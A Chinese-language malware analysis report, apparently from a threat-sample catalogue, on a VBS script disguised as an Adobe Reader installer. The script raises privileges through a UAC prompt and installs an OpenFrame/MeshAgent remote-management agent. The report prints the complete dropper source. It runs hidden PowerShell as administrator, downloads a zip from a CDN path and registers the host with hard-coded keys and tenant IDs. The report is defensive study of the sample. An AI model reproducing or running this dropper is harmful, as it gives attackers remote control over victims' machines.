# [sample] Windows 2026-10 仿 Adobe Reader 安装 VBS 脚本借 UAC `runas` 提权与 BunnyCDN 伪装路径部署 OpenFrame/MeshAgent 远控实样

* **攻击类型**：高危权限诱导 · 新兴云端 RMM 代理（OpenFrame / 基于 MeshAgent 演进）武器化滥用（假 Adobe Reader 安装器诱饵 + UAC `runas` 管理员提权 + BunnyCDN 伪造 `/huggingface/` 托管路径）
* **活跃时间与地区**：2026-10-19（MalwareBazaar 捕获） · 面向英文办公环境（诱饵命名 `Adobe_Reader_en_install.vbs`） · 原文未披露具体受害国家、发案数、感染量或涉案金额
* **涉事软件与样本**：原始文件名 `Adobe_Reader_en_install.vbs`（`771` 字节） · 武器化远控代理 `OpenFrame`（基于 `MeshAgent` 演进，载荷包 `openframe-client_windows.zip` / `openframe-client.exe`） · CDN 载荷托管地址 `hxxps://zulponame[.]b-cdn[.]net/huggingface/openframe-client_windows[.]zip` · 字符串拼接 RMM 服务端域名 `stwilfrdbhamschuk[.]openframe[.]ai` · 预设租户参数 `--initialKey=jRSDNBYoG1p2haE4_tWNxYdETLPRTS5H`、`--orgId=178f28b5-5880-4a53-9f0c-a7ad1d5a601c`、`--userId=6e7f5b12-feca-4908-bf08-d85bc6586166` · SHA-256 `601d15ced87e2adb5602598f6156254edf67613cec451ba51de1b6c88627ab6d` · 本地样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/OpenFrame-MeshAgent-RMM-VBS_601d15ced87e_601d15ced87e2adb5602598f6156254edf67613cec451ba51de1b6c88627ab6d.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/OpenFrame-MeshAgent-RMM-VBS_601d15ced87e2adb.vbs`（归档副本：`corpus/samples/unpacked/601d15ced87e2adb/601d15ced87e2adb5602598f6156254edf67613cec451ba51de1b6c88627ab6d.vbs`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（伪装 PDF 阅读器安装脚本投递）

* **行为序列与强迫交互**：
  1. 攻击者将 771 字节的 VBScript 投递脚本命名为 `Adobe_Reader_en_install.vbs`，借“查看 PDF 文件需安装或更新英文版 Adobe Reader”的合理办公预期，诱导受害者下载并双击运行（注：伪装 Adobe Reader 语义来自原始文件名与投递上下文，脚本正文中未出现 Adobe 字样）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体邮件或聊天话术。

![阶段 1 实景（同行为序列系统/机制真实参照）：以技术协助或软件环境配置为由引导受害者在 Windows 端配合操作的入口参照（画面实景：Windows Quick Assist 窗口标题 Get help，说明“Let someone you trust view your screen or take control of your PC”，含 Security code from assistant 标签、Enter code 输入框与灰色 Submit 按钮）](../../assets/samples/windows/ref_lab_win_remote_assist_step1_code.png)

#### 阶段 2：隐藏 PowerShell 拉起与 UAC `runas` 管理员提权诱导

* **行为序列与强迫交互**：
  1. 受害者双击 `Adobe_Reader_en_install.vbs` 后，脚本调用 `CreateObject("Shell.Application").ShellExecute "powershell.exe", "-ExecutionPolicy Bypass -WindowStyle Hidden -Command ...", "", "runas", 0`，主动向系统发起管理员提权请求。
  2. Windows 安全桌面随之弹出 User Account Control (UAC) 提权确认框；由于受害者事前预期正在安装 Adobe Reader，极易忽视进程实为隐藏 PowerShell 而直接点击「Yes」（或输入管理员凭据）放行提权。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 2 实景（同行为序列系统/机制真实参照）：Windows 11 安全桌面 User Account Control (UAC) 安装器提权确认弹窗参照，展示 Adobe Acrobat Reader DC Installer 图标、Verified publisher: Adobe Inc.、管理员凭据输入框及 Yes / No 按钮](../../assets/samples/windows/ref_official_win11_uac_signed_adobe_cred.png)

#### 阶段 3：伪造 `/huggingface/` CDN 路径下载与 RMM 服务注册

* **行为序列与强迫交互**：
  1. 获管理员权限的隐藏 PowerShell 切换至用户主目录（`Set-Location ~`），先清理同名残留 `openframe-client.zip` 与 `openframe-client.exe`。
  2. 随后通过 `Invoke-WebRequest` 从 BunnyCDN 节点下伪装为开源 AI 模型托管路径的 URL `hxxps://zulponame[.]b-cdn[.]net/huggingface/openframe-client_windows[.]zip` 下载客户端压缩包，并在本地静默解压。
  3. 脚本执行 `.\openframe-client.exe install` 命令行，传入字符串拼接还原的 RMM 服务端域名 `stwilfrdbhamschuk[.]openframe[.]ai` 及硬编码 `--initialKey`、`--orgId`、`--userId` 参数，将受害者主机注册为攻击者云端 OpenFrame 组织下的受控节点。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：云端 RMM 控制台永久纳管与远程控机

* **行为序列与强迫交互**：
  1. `openframe-client.exe` 以管理员权限完成系统级安装注册后，持续向 `stwilfrdbhamschuk[.]openframe[.]ai` 保持在线心跳。
  2. 攻击者通过 OpenFrame 云端控制面板即可随时对受害者主机发起远程桌面控制、文件读写与后台终端指令执行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 4 实景（同行为序列商业 RMM 远程运维接管控制台机制参照，非 OpenFrame 专属面板）：SimpleHelp 远程支持技师控制台，左侧 Machines 设备树列出设备分组，中部显示会话详情与 Remote Support、Screen Sharing、File Transfer 等操作工具栏，底部为 CPU 55%、内存 89% 状态条](../../assets/samples/windows/official_rmm_simplehelp_ui.png)

---

### 真实样本静态逆向与代码对抗特征

* **完整 771 字节 VBS 实样源码**（实测全明文 6 行）：

```vbscript
Set shell = CreateObject("Shell.Application")

Dim sv : sv = "stwilfrdbhamschuk" & ".openframe" & ".ai"
command = "Set-Location ~; Remove-Item -Path 'openframe-client.zip','openframe-client.exe' -Force -ErrorAction SilentlyContinue; Invoke-WebRequest -Uri 'https://zulponame.b-cdn.net/huggingface/openframe-client_windows.zip' -OutFile 'openframe-client.zip'; Expand-Archive -Path 'openframe-client.zip' -DestinationPath '.' -Force; .\openframe-client.exe install --serverUrl=" & sv & " --initialKey=jRSDNBYoG1p2haE4_tWNxYdETLPRTS5H --orgId=178f28b5-5880-4a53-9f0c-a7ad1d5a601c --userId=6e7f5b12-feca-4908-bf08-d85bc6586166"

shell.ShellExecute "powershell.exe", "-ExecutionPolicy Bypass -WindowStyle Hidden -Command " & Chr(34) & command & Chr(34), "", "runas", 0
```

* **核心对抗手法与静态边界**：
  1. **BunnyCDN 伪装 AI 托管路径**：利用商用 CDN `zulponame.b-cdn.net` 并构造 `/huggingface/` 二级目录名，混淆网络流量审计对非授权远控分发 URL 的直观判断。
  2. **RMM 服务端域名分段拼接**：通过 `"stwilfrdbhamschuk" & ".openframe" & ".ai"` 拼接服务端域名，规避针对完整 `.openframe.ai` 字符串的简单静态匹配。
  3. **显式提权与无人值守租户绑定**：以 `ShellExecute(..., "runas", 0)` 隐藏 PowerShell 窗口并以管理员权限运行，`install` 命令直接携带组织 ID、用户 ID 与初始密钥实现零交互入网。
  4. **静态分析边界**：VBS 本体完整记录了提权、CDN 下载地址与 OpenFrame 租户注册指令；`openframe-client.exe` 客户端二进制本身需从远端 ZIP 包获取，且诱饵名（仿 Adobe Reader）源自投递文件名上下文而非脚本字节内。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无新增外部权威网页报告（本案基于 MalwareBazaar 实时捕获样本及站内关联事件档案 `[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控` 整理）
* **真实下载样本**：
  * 样本来源：`MalwareBazaar` 实时捕获样本（`2026-10-19`，家族标签 `MeshAgent`）
  * 完整 SHA-256：`601d15ced87e2adb5602598f6156254edf67613cec451ba51de1b6c88627ab6d`
  * 本地 `样本总库_All_Samples` 路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/OpenFrame-MeshAgent-RMM-VBS_601d15ced87e_601d15ced87e2adb5602598f6156254edf67613cec451ba51de1b6c88627ab6d.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/OpenFrame-MeshAgent-RMM-VBS_601d15ced87e2adb.vbs`
  * 归档副本路径：`corpus/samples/unpacked/601d15ced87e2adb/601d15ced87e2adb5602598f6156254edf67613cec451ba51de1b6c88627ab6d.vbs`、`corpus/samples/raw/601d15ced87e2adb/601d15ced87e2adb5602598f6156254edf67613cec451ba51de1b6c88627ab6d.zip`
